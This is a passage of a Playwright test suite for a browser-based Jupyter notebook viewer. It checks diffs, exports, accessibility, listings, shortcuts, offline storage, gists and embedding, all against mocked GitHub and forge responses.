  assert(await page.evaluate(() => /2 modified/.test(document.querySelector('#d-summary').textContent)), 'no diff');
}));

test('compare pages pass axe', async () => {
  const axeFile = require.resolve('axe-core/axe.min.js');
  for (const [name, opts] of [['pick', { hash: '#/compare' }], ['diff', { hash: CMP, raw: byRef }]]) {
    await run({ ...opts, settle: 400 }, async ({ page }) => {
      await page.evaluate(fs.readFileSync(axeFile, 'utf8'));
      const v = await page.evaluate(() => axe.run(document, { runOnly: ['wcag2a', 'wcag2aa', 'best-practice'] }).then(r => r.violations.map(x => `${x.id} (${x.nodes.length})`)));
      assert(!v.length, { name, v });
    });
  }
});

test('cell actions: copy code, table CSV copy/download, and plot save link (cleaned on export and print)', () => {
  const png1x1 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';
  const srcCode = 'x = 1\nprint("hi, world")';
  const doc = nb([
    md('# Intro'),
    code(srcCode, [
      { output_type: 'display_data', metadata: {}, data: { 'text/html': ['<table><thead><tr><th>Name</th><th>Note</th></tr></thead><tbody><tr><td>a, b</td><td>say "ok"</td></tr></tbody></table>'] } },
      { output_type: 'display_data', metadata: {}, data: { 'image/png': [png1x1] } },
    ]),
  ]);
  return run({
    hash: H, settle: 400, raw: () => ({ body: JSON.stringify(doc) }),
    init: 'window.__copied = []; Object.defineProperty(navigator, "clipboard", { value: { writeText: t => { window.__copied.push(t); return Promise.resolve(); } } });',
  }, async ({ page }) => {
    await page.click('#toggle-lines');
    const copyBtns = await page.locator('.cell-copy').count();
    assert(copyBtns === 1, { copyBtns });
    await page.locator('.cell-copy').click({ force: true });
    await page.locator('.table-copy-csv').click({ force: true });
    const [dlCsv] = await Promise.all([
      page.waitForEvent('download'),
      page.locator('.table-dl-csv').click({ force: true }),
    ]);
    fs.mkdirSync(OUT, { recursive: true });
    const csvFile = path.join(OUT, 'table-export.csv');
    await dlCsv.saveAs(csvFile);
    const csvText = fs.readFileSync(csvFile, 'utf8');

    const r = await page.evaluate(() => ({
      copied: window.__copied,
      saveHref: document.querySelector('.img-save').getAttribute('href'),
      saveDl: document.querySelector('.img-save').getAttribute('download'),
    }));
    assert(r.copied[0] === srcCode, r.copied);
    assert(r.copied[1] === 'Name,Note\n"a, b","say ""ok"""\n', r.copied);
    assert(csvText === r.copied[1], csvText);
    assert(r.saveHref.startsWith('data:image/png;base64,') && r.saveDl === 'output.png', r);

    // Find must skip our own button labels.
    await page.click('#find-btn');
    await page.fill('#find-input', 'Copy CSV');
    await page.waitForTimeout(250);
    assert(await page.evaluate(() => /No matches/.test(document.querySelector('#find-count').textContent)), 'find matched button label');

    // HTML export strips all cell and output action controls.
    await page.click('#export-menu summary');
    const [dlHtml] = await Promise.all([
      page.waitForEvent('download'),
      page.click('[data-export="html"]'),
    ]);
    const htmlFile = path.join(OUT, 'actions-export.html');
    await dlHtml.saveAs(htmlFile);
    const exported = fs.readFileSync(htmlFile, 'utf8');
    const body = exported.split('<div class="cells">')[1] || '';
    assert(!/cell-actions|cell-copy|out-actions|table-copy-csv|img-save/.test(body), 'export kept action buttons');

    await page.emulateMedia({ media: 'print' });
    const hiddenPrint = await page.evaluate(() => (
      getComputedStyle(document.querySelector('.cell-actions')).display === 'none'
      && getComputedStyle(document.querySelector('.out-actions')).display === 'none'
    ));
    assert(hiddenPrint, 'actions not hidden in print');
  });
});

test('listings: filter and sort toggle on All notebooks, plus filter on long folders and user repos', async () => {
  const tree = {
    truncated: false,
    tree: [
      { path: 'alpha/train.ipynb', type: 'blob', size: 1024 },
      { path: 'beta/eval.ipynb', type: 'blob', size: 2048 },
      { path: 'alpha/prep.ipynb', type: 'blob', size: 512 },
    ],
  };
  const dates = {
    'alpha/train.ipynb': '2024-03-01T10:00:00Z',
    'beta/eval.ipynb': '2026-05-04T08:00:00Z',
    'alpha/prep.ipynb': '2025-01-02T09:00:00Z',
  };
  await run({
    hash: '#/github/o/r/notebooks/main', settle: 500,
    init: `localStorage.setItem('nbv.token', JSON.stringify('ghp_testtoken'))`,
    api: u => {
      const url = decodeURIComponent(u);
      if (/^https:\/\/api\.github\.com\/user$/.test(u)) return { body: { login: 'octo' } };
      if (/git\/trees\/main\?recursive=1/.test(u)) return { body: tree };
      const m = url.match(/\/commits\?path=([^&]+)/);
      return m && dates[m[1]] ? { body: [{ sha: 'abc', commit: { message: 'm', committer: { date: dates[m[1]] } } }] } : null;
    },
  }, async ({ page, requests }) => {
    await page.waitForSelector('#list-filter');
    const reqBefore = requests.length;
    await page.fill('#list-filter', 'alpha');
    const filtered = await page.evaluate(() => ({
      shown: [...document.querySelectorAll('.listing .entry')].filter(e => !e.hidden).map(e => e.querySelector('.name').textContent),
      count: document.querySelector('#list-count').textContent,
    }));
    assert(filtered.shown.join(' ') === 'alpha/prep.ipynb alpha/train.ipynb', filtered);
    assert(/2 of 3 notebooks/.test(filtered.count) && /newest first/.test(filtered.count), filtered.count);

    await page.click('#list-sort');
    const byPath = await page.evaluate(() => ({
      shown: [...document.querySelectorAll('.listing .entry')].filter(e => !e.hidden).map(e => e.querySelector('.name').textContent),
      count: document.querySelector('#list-count').textContent,
      btn: document.querySelector('#list-sort').textContent,
    }));
    assert(byPath.shown.join(' ') === 'alpha/prep.ipynb alpha/train.ipynb' && /ordered by path/.test(byPath.count) && byPath.btn === 'Newest first', byPath);

    await page.fill('#list-filter', '');
    const allByPath = await page.evaluate(() => [...document.querySelectorAll('.listing .entry')].filter(e => !e.hidden).map(e => e.querySelector('.name').textContent));
    assert(allByPath.join(' ') === 'alpha/prep.ipynb alpha/train.ipynb beta/eval.ipynb', allByPath);

    await page.fill('#list-filter', 'nope');
    assert(await page.evaluate(() => !document.querySelector('#list-empty').hidden), 'empty state missing');
    assert(requests.length === reqBefore, 'filtering made network requests');
  });

  // Long folder (>= 8 entries) gets a filter that cooperates with Notebooks only.
  const folder = Array.from({ length: 8 }, (_, i) => ({
    name: i < 4 ? `nb-${i}.ipynb` : `file-${i}.txt`,
    path: i < 4 ? `nb-${i}.ipynb` : `file-${i}.txt`,
    type: 'file', size: 100, html_url: 'https://github.com/o/r',
  }));
  await run({
    hash: '#/github/o/r/tree/main', settle: 400,
    api: u => (/\/contents/.test(u) ? { body: folder } : null),
  }, async ({ page }) => {
    await page.waitForSelector('#list-filter');
    await page.fill('#list-filter', 'file-');
    assert(await page.evaluate(() => /4 matching items/.test(document.querySelector('#list-count').textContent)), 'folder filter count');
    await page.check('#only-nb');
    assert(await page.evaluate(() => /0 matching items/.test(document.querySelector('#list-count').textContent) && !document.querySelector('#list-empty').hidden), 'folder filter + only-nb');
  });

  // Long user repo list (>= 8 repos) filters by name and description.
  const repos = Array.from({ length: 8 }, (_, i) => ({
    name: i === 2 ? 'ml-notebooks' : `repo-${i}`,
    owner: { login: 'ada' },
    description: i === 5 ? 'Jupyter tutorials for vision' : '',
    language: 'Python',
    private: false,
  }));
  await run({
    hash: '#/github/ada', settle: 400,
    api: u => (/\/users\/ada\/repos/.test(u) ? { body: repos } : null),
  }, async ({ page }) => {
    await page.waitForSelector('#list-filter');
    await page.fill('#list-filter', 'vision');
    const r = await page.evaluate(() => ({
      shown: [...document.querySelectorAll('.listing .entry')].filter(e => !e.hidden).map(e => e.querySelector('.name').textContent),
      count: document.querySelector('#list-count').textContent,
    }));
    assert(r.shown.join(' ') === 'repo-5' && /1 of 8 public repositories/.test(r.count), r);
  });
});

test('keyboard shortcuts: ? button and key, notebook navigation and toggles, and Compare stepping', async () => {
  const doc = nb([md('# First heading'), code('a = 1', [{ output_type: 'stream', name: 'stdout', text: ['1\n'] }]), code('b = 2')]);
  await run({ hash: H, settle: 400, raw: () => ({ body: JSON.stringify(doc) }) }, async ({ page }) => {
    await page.click('#shortcuts-btn');
    assert(await page.evaluate(() => document.querySelector('#shortcuts-dialog').open), '#shortcuts-btn did not open shortcuts');
    await page.keyboard.press('?');
    assert(await page.evaluate(() => !document.querySelector('#shortcuts-dialog').open), '? did not close shortcuts');
    await page.keyboard.press('?');
    assert(await page.evaluate(() => document.querySelector('#shortcuts-dialog').open), '? did not open shortcuts');
    await page.keyboard.press('?');

    const tips = await page.evaluate(() => ({
      code: document.querySelector('#toggle-code').title,
      out: document.querySelector('#toggle-outputs').title,
      toc: document.querySelector('#toc-menu summary').title,
    }));
    assert(/press c/.test(tips.code) && /press o/.test(tips.out) && /press t/.test(tips.toc), tips);

    await page.keyboard.press('j');
    await page.keyboard.press('j');
    assert(await page.evaluate(() => document.activeElement === document.querySelectorAll('.cell')[1]), 'j did not step to cell 2');
    await page.keyboard.press('k');
    assert(await page.evaluate(() => document.activeElement === document.querySelectorAll('.cell')[0]), 'k did not step back to cell 1');

    await page.keyboard.press('c');
    await page.keyboard.press('o');
    await page.keyboard.press('t');
    const toggled = await page.evaluate(() => ({
      code: document.body.classList.contains('hide-code'),
      out: document.body.classList.contains('hide-outputs'),
      toc: document.querySelector('#toc-menu').open,
    }));
    assert(toggled.code && toggled.out && toggled.toc, toggled);
  });

  // In Compare: j / k step changes, o toggles outputs, and buttons carry shortcut hints.
  await run({ hash: CMP, settle: 400, raw: byRef }, async ({ page }) => {
    const tips = await page.evaluate(() => ({
      next: document.querySelector('#d-next').title,
      prev: document.querySelector('#d-prev').title,
      out: document.querySelector('#d-outputs').title,
    }));
    assert(/press j/.test(tips.next) && /press k/.test(tips.prev) && /press o/.test(tips.out), tips);
    await page.keyboard.press('j');
    assert(await page.evaluate(() => /Change 1 of/.test(document.querySelector('#d-pos').textContent)), 'j in compare');
    await page.keyboard.press('o');
    assert(await page.evaluate(() => document.querySelector('#d-outputs').getAttribute('aria-pressed') === 'true'), 'o in compare');
  });
});

test('notebook notes: clean notebooks stay quiet; out-of-order, unexecuted, error and heavy outputs appear with jumps', async () => {
  await run({ hash: H, settle: 350, raw: () => ({ body: JSON.stringify(nb([md('# Clean'), code('x = 1', [], 1), code('y = 2', [], 2)])) }) }, async ({ page }) => {
    assert(await page.evaluate(() => !document.querySelector('#nb-health')), 'clean notebook showed notes');
  });

  const noisy = nb([
    code('x = 1', [], 5),
    code('y = 2', [{ output_type: 'error', ename: 'ValueError', evalue: 'bad', traceback: ['ValueError: bad'] }], 2),
    code('z = 3', [], null),
    code('big()', [{ output_type: 'stream', name: 'stdout', text: ['a'.repeat(600000)] }], 6),
  ]);
  await run({ hash: H, settle: 400, raw: () => ({ body: JSON.stringify(noisy) }) }, async ({ page }) => {
    const sum = await page.evaluate(() => document.querySelector('#nb-health summary').textContent);
    assert(/1 error/.test(sum) && /1 cell out of order/.test(sum) && /1 unexecuted code cell/.test(sum) && /in outputs/.test(sum), sum);
    await page.click('#nb-health summary');
    await page.locator('.health-jump[data-jump-cell="2"]').first().click();
    assert(await page.evaluate(() => document.querySelectorAll('.cell')[1].classList.contains('cell-target')), 'jump did not highlight cell 2');
  });
});

test('cross-forge URLs: Hugging Face, GitLab and Codeberg blob links open as raw notebooks (and work in Compare)', async () => {
  const cases = [
    ['https://huggingface.co/datasets/org/ds/blob/main/dir/nb.ipynb', 'https://huggingface.co/datasets/org/ds/resolve/main/dir/nb.ipynb'],
    ['https://gitlab.com/group/sub/proj/-/blob/main/path/nb.ipynb', 'https://gitlab.com/group/sub/proj/-/raw/main/path/nb.ipynb'],
    ['https://codeberg.org/owner/repo/src/branch/main/nb.ipynb', 'https://codeberg.org/owner/repo/raw/branch/main/nb.ipynb'],
  ];
  for (const [pasted, want] of cases) {
    await run({
      hash: '#/', settle: 300,
      other: u => (u === want ? { body: JSON.stringify(good) } : null),
    }, async ({ page, requests }) => {
      await page.fill('#hero-input', pasted);
      await page.press('#hero-input', 'Enter');
      await page.waitForSelector('.cell');
      assert(requests.includes(want), { pasted, want, requests });
    });
  }

  // Also works in Compare Two links.
  const hfA = 'https://huggingface.co/org/a/blob/main/nb.ipynb';
  const glB = 'https://gitlab.com/org/b/-/blob/main/nb.ipynb';
  await run({
    hash: '#/compare', settle: 300,
    other: u => {
      if (u === 'https://huggingface.co/org/a/resolve/main/nb.ipynb') return { body: JSON.stringify(oldNb) };
      if (u === 'https://gitlab.com/org/b/-/raw/main/nb.ipynb') return { body: JSON.stringify(newNb) };
      return null;
    },
  }, async ({ page }) => {
    await page.fill('#link-a', hfA);
    await page.fill('#link-b', glB);
    await page.click('#links-form button[type="submit"]');
    await page.waitForSelector('.diffview');
    assert(await page.evaluate(() => /2 modified/.test(document.querySelector('#d-summary').textContent)), 'cross-forge compare failed');
  });
});

test('media outputs: audio/* and video/* MIME bundles render controls, invalid base64 falls back, and HTML <audio> stays visible', () => {
  const wavB64 = 'UklGRiQAAABXQVZFZm10IBAAAAABAAEAQB8AAIA+AAACABAAZGF0YQAAAAA=';
  const doc = nb([
    code('Audio()', [{ output_type: 'display_data', metadata: {}, data: { 'audio/wav': [wavB64] } }]),
    code('Video()', [{ output_type: 'display_data', metadata: {}, data: { 'video/mp4': [wavB64] } }]),
    code('Bad()', [{ output_type: 'display_data', metadata: {}, data: { 'audio/wav': ['not valid!!'], 'text/plain': ['fallback text'] } }]),
    code('HtmlAudio()', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': [`<audio controls src="data:audio/wav;base64,${wavB64}"></audio>`] } }]),
  ]);
  return run({ hash: H, settle: 400, raw: () => ({ body: JSON.stringify(doc) }) }, async ({ page }) => {
    const r = await page.evaluate(() => ({
      audios: document.querySelectorAll('.cells audio[controls]').length,
      videos: document.querySelectorAll('.cells video[controls]').length,
      audioSrc: (document.querySelector('.media-out audio') || {}).getAttribute('src') || '',
      videoSave: (document.querySelector('.media-out video ~ .out-actions a') || {}).getAttribute('download') || '',
      fallback: document.querySelectorAll('.cell')[2].textContent.includes('fallback text'),
    }));
    assert(r.audios === 2 && r.videos === 1, r);
    assert(r.audioSrc.startsWith('data:audio/wav;base64,') && r.videoSave === 'output.mp4', r);
    assert(r.fallback, r);

    await page.click('#export-menu summary');
    const [dlHtml] = await Promise.all([
      page.waitForEvent('download'),
      page.click('[data-export="html"]'),
    ]);
    const htmlFile = path.join(OUT, 'media-export.html');
    await dlHtml.saveAs(htmlFile);
    const html = fs.readFileSync(htmlFile, 'utf8');
    assert(/media-src data:/.test(html), 'exported HTML CSP missing media-src data:');
  });
});

test('compare: HTML diff export, Copy link, and visual plot diff modes (slider and pixel diff)', () => {
  const svg = (fill) => `<svg xmlns="http://www.w3.org/2000/svg" width="4" height="3"><rect width="4" height="3" fill="${fill}"/></svg>`;
  const plotCell = (src, fill) => ({
    cell_type: 'code', source: [src], metadata: {}, execution_count: 1,
    outputs: [{ output_type: 'display_data', metadata: {}, data: { 'image/svg+xml': svg(fill) } }],
  });
  const aDoc = nb([plotCell('plot("red")', 'red')]);
  const bDoc = nb([plotCell('plot("blue")', 'blue')]);
  return run({
    hash: CMP, settle: 400,
    raw: u => (u.includes('/oldref/') ? { body: JSON.stringify(aDoc) } : u.includes('/newref/') ? { body: JSON.stringify(bDoc) } : null),
    init: 'window.__copied = []; Object.defineProperty(navigator, "clipboard", { value: { writeText: t => { window.__copied.push(t); return Promise.resolve(); } } });',
  }, async ({ page }) => {
    await page.click('#d-copy-link');
    const copied = await page.evaluate(() => window.__copied);
    assert(copied.length === 1 && copied[0].endsWith('/compare/github/o/r/oldref...newref/dir/nb.ipynb'), copied);

    await page.click('#d-outputs');
    await page.waitForSelector('.imgdiff img');

    // Slider curtain mode
    await page.click('[data-img-mode="slider"]');
    await page.waitForSelector('.slider-range');
    await page.locator('.slider-range').fill('25');
    await page.locator('.slider-range').dispatchEvent('input');
    const sliderState = await page.evaluate(() => ({
      sideHidden: document.querySelector('.imgdiff').hidden,
      sliderHidden: document.querySelector('.imgdiff-slider').hidden,
      split: document.querySelector('.slider-stage').style.getPropertyValue('--split'),
    }));
    assert(sliderState.sideHidden && !sliderState.sliderHidden && sliderState.split === '25%', sliderState);

    // Pixel diff mode
    await page.click('[data-img-mode="pixel"]');
    await page.waitForFunction(() => /pixels differ/.test((document.querySelector('.imgdiff-canvas .imgmeta') || {}).textContent || ''), null, { timeout: 10000 });
    const pixelState = await page.evaluate(() => {
      const c = document.querySelector('.imgdiff-canvas canvas');
      return { w: c && c.width, h: c && c.height, meta: document.querySelector('.imgdiff-canvas .imgmeta').textContent };
    });
    assert(pixelState.w === 4 && pixelState.h === 3 && /12 pixels differ \(100\.0%\)/.test(pixelState.meta), pixelState);

    // Export standalone HTML diff: script-free CSP, keeps diff lines and side-by-side images, strips interactive mode controls.
    const [dl] = await Promise.all([
      page.waitForEvent('download'),
      page.click('#d-export-html'),
    ]);
    fs.mkdirSync(OUT, { recursive: true });
    const f = path.join(OUT, 'diff-export.html');
    await dl.saveAs(f);
    const html = fs.readFileSync(f, 'utf8');
    const body = html.split('<div class="diff">')[1] || '';
    assert(/default-src 'none'/.test(html) && !/<script\b/i.test(html), 'diff HTML export is not script-free');
    assert(/<span class="dw">red<\/span>/.test(body) && /data:image\/svg\+xml/.test(body), 'diff HTML missing lines or plot');
    assert(!/imgdiff-modes|imgdiff-slider|imgdiff-canvas/.test(body), 'diff HTML kept interactive plot controls');
  });
});

test('offline shelf: lists saved notebooks with offline badges on recents, removes one item, and opens offline', () => {
  const docA = JSON.stringify(nb([md('alpha offline content')]));
  const docB = JSON.stringify(nb([md('beta offline content')]));
  let offline = false;
  return run({
    hash: '#/github/o/r/blob/main/a.ipynb', settle: 450,
    raw: u => {
      if (offline) return { abort: true };
      if (u.endsWith('/a.ipynb')) return { body: docA };
      if (u.endsWith('/b.ipynb')) return { body: docB };
      return null;
    },
  }, async ({ page }) => {
    await page.waitForSelector('.cell');
    await page.evaluate(() => { location.hash = '#/github/o/r/blob/main/b.ipynb'; });
    await page.waitForFunction(() => document.querySelector('#cells') && document.querySelector('#cells').textContent.includes('beta offline content'));
    await page.waitForTimeout(300);

    await page.evaluate(() => { location.hash = '#/'; });
    await page.waitForSelector('#offline-home:not([hidden])');
    const before = await page.evaluate(() => ({
      items: [...document.querySelectorAll('#offline-home .offline-list .entry .name')].map(e => e.textContent),
      badges: document.querySelectorAll('#recent-list .tag').length,
      head: document.querySelector('#offline-home h2').textContent,
    }));
    assert(before.head === 'Saved for offline reading' && before.items.length === 2 && before.badges === 2, before);

    // Remove one notebook from the shelf.
    await page.locator('#offline-home .off-rm').first().click();
    await page.waitForFunction(() => document.querySelectorAll('#offline-home .offline-list .entry').length === 1);
    const after = await page.evaluate(() => ({
      items: [...document.querySelectorAll('#offline-home .offline-list .entry .name')].map(e => e.textContent),
      badges: document.querySelectorAll('#recent-list .tag').length,
    }));
    assert(after.items.length === 1 && after.badges === 1, after);

    // Open the remaining notebook from the shelf while offline.
    offline = true;
    await page.locator('#offline-home .offline-list .entry a').first().click();
    await page.waitForSelector('#offline-note');
    assert(await page.evaluate(() => /offline content/.test(document.querySelector('#cells').textContent)), 'shelf link did not open saved notebook offline');
  });
});

test('branch and tag switcher: lazy-loads on open, filters long lists, and switches ref preserving path', () => {
  const branches = Array.from({ length: 10 }, (_, i) => ({ name: i === 0 ? 'main' : i === 1 ? 'dev' : `feat-${i}` }));
  const tags = [{ name: 'v1.0.0' }, { name: 'v2.0.0' }];
  return run({
    hash: '#/github/o/r/blob/main/dir/nb.ipynb', settle: 400,
    raw: u => {
      if (u.includes('/main/dir/nb.ipynb')) return { body: JSON.stringify(nb([md('on main branch')])) };
      if (u.includes('/dev/dir/nb.ipynb')) return { body: JSON.stringify(nb([md('on dev branch')])) };
      return null;
    },
    api: u => {
      if (/\/branches/.test(u)) return { body: branches };
      if (/\/tags/.test(u)) return { body: tags };
      return null;
    },
  }, async ({ page, requests }) => {
    await page.waitForSelector('.ref-menu summary');
    assert(!requests.some(u => /\/(branches|tags)/.test(u)), 'ref switcher fetched before opening');

    await page.click('.ref-menu summary');
    await page.waitForSelector('.ref-filter');
    const loaded = await page.evaluate(() => ({
      current: (document.querySelector('.ref-item[aria-current="true"]') || {}).textContent,
      total: document.querySelectorAll('.ref-item').length,
    }));
    assert(/main/.test(loaded.current) && loaded.total === 12, loaded);

    const reqCount = requests.length;
    await page.fill('.ref-filter', 'dev');
    const filtered = await page.evaluate(() => [...document.querySelectorAll('.ref-item')].filter(a => !a.hidden).map(a => a.dataset.refName));
    assert(filtered.join(' ') === 'dev' && requests.length === reqCount, { filtered });

    await page.locator('.ref-item:not([hidden])').first().click();
    await page.waitForFunction(() => location.hash === '#/github/o/r/blob/dev/dir/nb.ipynb');
    await page.waitForFunction(() => document.querySelector('#cells') && document.querySelector('#cells').textContent.includes('on dev branch'));
  });
});

test('per-cell collapse: prompt toggles and Jupyter metadata/tags hide and reveal code and outputs cleanly', () => {
  const doc = nb([
    code('a = 1', [{ output_type: 'stream', name: 'stdout', text: ['out-one\n'] }], 1),
    { ...code('b = 2', [{ output_type: 'stream', name: 'stdout', text: ['out-two\n'] }], 2), metadata: { jupyter: { source_hidden: true }, collapsed: true } },
    { ...code('c = 3', [
      { output_type: 'display_data', metadata: {}, data: { 'text/plain': ['first-out'] } },
      { output_type: 'display_data', metadata: {}, data: { 'text/plain': ['second-out'] } },
    ], 3), metadata: { tags: ['hide-input', 'hide-output'] } },
  ]);
  return run({ hash: H, settle: 400, raw: () => ({ body: JSON.stringify(doc) }) }, async ({ page }) => {
    const init = await page.evaluate(() => {
      const cells = [...document.querySelectorAll('.cell')];
      return cells.map(c => ({
        src: c.classList.contains('is-src-collapsed'),
        out: c.classList.contains('is-out-collapsed'),
        reveals: [...c.querySelectorAll('.cell-reveal')].map(b => b.textContent),
      }));
    });
    assert(!init[0].src && !init[0].out && init[0].reveals.length === 0, init);
    assert(init[1].src && init[1].out && init[1].reveals.join('|') === 'Show code|Show output', init);
    assert(init[2].src && init[2].out && init[2].reveals.join('|') === 'Show code|Show 2 outputs', init);

    // Toggle cell 1 source and output collapse/expand.
    await page.locator('.cell').nth(0).locator('.prompt-toggle.in').click();
    assert(await page.evaluate(() => document.querySelectorAll('.cell')[0].classList.contains('is-src-collapsed')), 'cell 1 src did not collapse');
    await page.locator('.cell').nth(0).locator('.cell-reveal-src').click();
    assert(await page.evaluate(() => !document.querySelectorAll('.cell')[0].classList.contains('is-src-collapsed') && !document.querySelectorAll('.cell')[0].querySelector('.cell-reveal-src')), 'cell 1 src did not expand');

    await page.locator('.cell').nth(0).locator('.prompt-toggle.out').click();
    assert(await page.evaluate(() => document.querySelectorAll('.cell')[0].classList.contains('is-out-collapsed')), 'cell 1 out did not collapse');
    await page.locator('.cell').nth(0).locator('.cell-reveal-out').click();
    assert(await page.evaluate(() => !document.querySelectorAll('.cell')[0].classList.contains('is-out-collapsed') && !document.querySelectorAll('.cell')[0].querySelector('.out-reveal-row')), 'cell 1 out did not expand');

    // Find skips reveal buttons.
    await page.click('#find-btn');
    await page.fill('#find-input', 'Show code');
    await page.waitForTimeout(250);
    assert(await page.evaluate(() => /No matches/.test(document.querySelector('#find-count').textContent)), 'find matched cell-reveal button');

    // HTML export strips reveal buttons and expands collapsed cells.
    await page.click('#export-menu summary');
    const [dl] = await Promise.all([page.waitForEvent('download'), page.click('[data-export="html"]')]);
    fs.mkdirSync(OUT, { recursive: true });
    const f = path.join(OUT, 'collapse-export.html');
    await dl.saveAs(f);
    const body = fs.readFileSync(f, 'utf8').split('<div class="cells">')[1] || '';
    assert(!/cell-reveal|out-reveal-row|is-src-collapsed|is-out-collapsed/.test(body), 'export kept collapse controls');
  });
});

test('multi-notebook gist: renders in place with file tabs, switches files, and supports pinned revisions', async () => {
  const gistId = 'abc123def456';
  const revSha = '0123456789abcdef';
  const gistDoc = (tag) => ({
    id: gistId,
    description: 'Demo multi-notebook gist',
    html_url: `https://gist.github.com/octo/${gistId}`,
    owner: { login: 'octo' },
    files: {
      'README.md': { filename: 'README.md', raw_url: `https://gist.githubusercontent.com/octo/${gistId}/raw/${tag}/README.md` },
      'first.ipynb': { filename: 'first.ipynb', raw_url: `https://gist.githubusercontent.com/octo/${gistId}/raw/${tag}/first.ipynb` },
      'second.ipynb': { filename: 'second.ipynb', raw_url: `https://gist.githubusercontent.com/octo/${gistId}/raw/${tag}/second.ipynb` },
    },
  });
  await run({
    hash: `#/gist/${gistId}`, settle: 400,
    api: u => {
      if (u === `https://api.github.com/gists/${gistId}`) return { body: gistDoc('latest') };
      if (u === `https://api.github.com/gists/${gistId}/${revSha}`) return { body: gistDoc('pinned') };
      return null;
    },
    other: u => {
      const m = u.match(/\/raw\/(latest|pinned)\/(first|second)\.ipynb$/);
      return m ? { body: JSON.stringify(nb([md(`${m[2]} ${m[1]}`)])) } : null;
    },
  }, async ({ page }) => {
    await page.waitForSelector('.gist-files');
    const first = await page.evaluate(() => ({
      tabs: [...document.querySelectorAll('.gist-tab')].map(a => ({ name: a.textContent, cur: a.getAttribute('aria-current') })),
      text: document.querySelector('#cells').textContent,
      crumbs: document.querySelector('.crumbs').textContent,
    }));
    assert(first.tabs.length === 2 && first.tabs[0].name === 'first.ipynb' && first.tabs[0].cur === 'page', first);
    assert(first.text.includes('first latest') && /Gist/.test(first.crumbs), first);

    await page.locator('.gist-tab').nth(1).click();
    await page.waitForFunction(want => location.hash === want, `#/gist/${gistId}/second.ipynb`);
    await page.waitForFunction(() => document.querySelector('#cells') && document.querySelector('#cells').textContent.includes('second latest'));

    await page.evaluate(h => { location.hash = h; }, `#/gist/${gistId}/${revSha}/second.ipynb`);
    await page.waitForFunction(() => document.querySelector('#cells') && document.querySelector('#cells').textContent.includes('second pinned'));
  });
});

test('smarter embeds: dialog updates snippet options live, and embed mode filters cells, hides code, and posts height', async () => {
  const doc = nb([
    md('cell one text'),
    code('x = 2', [{ output_type: 'stream', name: 'stdout', text: ['cell two out\n'] }], 2),
    md('cell three text'),
  ]);
  await run({ hash: H, settle: 400, raw: () => ({ body: JSON.stringify(doc) }) }, async ({ page }) => {
    await page.click('#embed-btn');
    await page.waitForSelector('#embed-dialog[open]');
    await page.fill('#embed-cells', '2-3');
    await page.check('#embed-hide-code');
    await page.check('#embed-hide-outputs');
    await page.selectOption('#embed-theme', 'dark');
    const snippet = await page.inputValue('#embed-code');
    assert(snippet.includes('/embed/github/o/r/blob/main/t.ipynb?cells=2-3&hide-code=1&hide-outputs=1&theme=dark'), snippet);
  });

  // Simulated embed shell: slices to cell 2, hides code, applies theme.
  await run({
    hash: H, settle: 400, raw: () => ({ body: JSON.stringify(doc) }),
    init: `
      window.NBV_EMBED_OPTS = { cells: [2, 2], hideCode: true, hideOutputs: false, theme: 'dark' };
      const applyEmbed = () => {
        if (!document.documentElement) return false;
        document.documentElement.dataset.embed = '1';
        document.documentElement.dataset.theme = 'dark';
        return true;
      };
      if (!applyEmbed()) new MutationObserver((_, o) => { if (applyEmbed()) o.disconnect(); }).observe(document, { childList: true });
    `,
  }, async ({ page }) => {
    const r = await page.evaluate(() => ({
      cells: document.querySelectorAll('.cell').length,
      text: document.querySelector('#cells').textContent,
      hideCode: document.body.classList.contains('hide-code'),
      theme: document.documentElement.dataset.theme,
      toolbarHidden: getComputedStyle(document.querySelector('.bar')).display === 'none',
    }));
    assert(r.cells === 1 && r.text.includes('cell two out') && !r.text.includes('cell one') && !r.text.includes('cell three'), r);
    assert(r.hideCode && r.theme === 'dark' && r.toolbarHidden, r);
  });

  // Real embed-boot.js inside a same-origin iframe posts nbview:height to its parent.
  await run({ hash: '#/', settle: 300, serviceWorkers: 'block' }, async ({ page, ctx, base }) => {
    await ctx.route('**/host.html', r => r.fulfill({ contentType: 'text/html', body: '<!doctype html><title>host</title><body></body>' })); // somebody else's page, without this site's policy
    await page.goto(base + '/host.html');
    const msg = await page.evaluate(() => new Promise((resolve, reject) => {
      const timer = setTimeout(() => reject(new Error('no nbview:height message received')), 3000);
      window.addEventListener('message', e => {
        if (e.data && e.data.type === 'nbview:height') { clearTimeout(timer); resolve(e.data); }
      });
      const f = document.createElement('iframe');
      f.srcdoc = '<!doctype html><html><head><meta name="nbv-embed" content="#/github/o/r/blob/main/t.ipynb"><meta name="nbv-embed-opts" content="{&quot;theme&quot;:&quot;dark&quot;}"><script src="/assets/js/embed-boot.js"></script></head><body style="margin:0;height:240px">ok</body></html>';
      document.body.append(f);
    }));
    assert(msg && msg.type === 'nbview:height' && msg.height >= 240, msg);
  });
});

test('embed: the page the Function sends renders on somebody else’s site, under its real policy', async () => {
  const root = path.join(__dirname, '..');
  const { onRequest } = await import(require('url').pathToFileURL(path.join(root, 'functions', 'embed', '[[path]].js')).href);
  const env = { ASSETS: { fetch: async () => new Response(fs.readFileSync(path.join(root, 'index.html'), 'utf8')) } };
  await run({ hash: '', raw: nb([md('hello $x^2$'), code('x = 1')]), serviceWorkers: 'block' }, async ({ page, ctx, base }) => {
    const missing = [];
    page.on('response', r => { if (r.url().startsWith(base) && r.status() >= 400) missing.push(r.url()); });
    await ctx.route('**/embed/**', async r => {
      const res = await onRequest({ request: new Request(r.request().url()), env });
      return r.fulfill({ status: res.status, headers: Object.fromEntries(res.headers), body: await res.text() });
    });
    await ctx.route('http://blog.example/**', r => r.fulfill({ contentType: 'text/html', body: `<!doctype html><title>blog</title><iframe src="${base}/embed/github/o/r/blob/main/deep/folder/t.ipynb?theme=dark" width="800" height="600"></iframe>` }));
    await page.goto('http://blog.example/post');
    const frame = page.frameLocator('iframe');
    await frame.locator('.cell').nth(1).waitFor({ timeout: 10000 });
    await frame.locator('.katex').first().waitFor({ timeout: 10000 });
    const styled = await frame.locator('.cells').evaluate(() => [...document.styleSheets].some(x => /assets\/css\/style\.css/.test(x.href || '') && x.cssRules.length > 0));
    assert(styled && !missing.length, { styled, missing });
  });
});

test('compare dialog: branch picker lists other branches and clicking one fills and compares', () => {
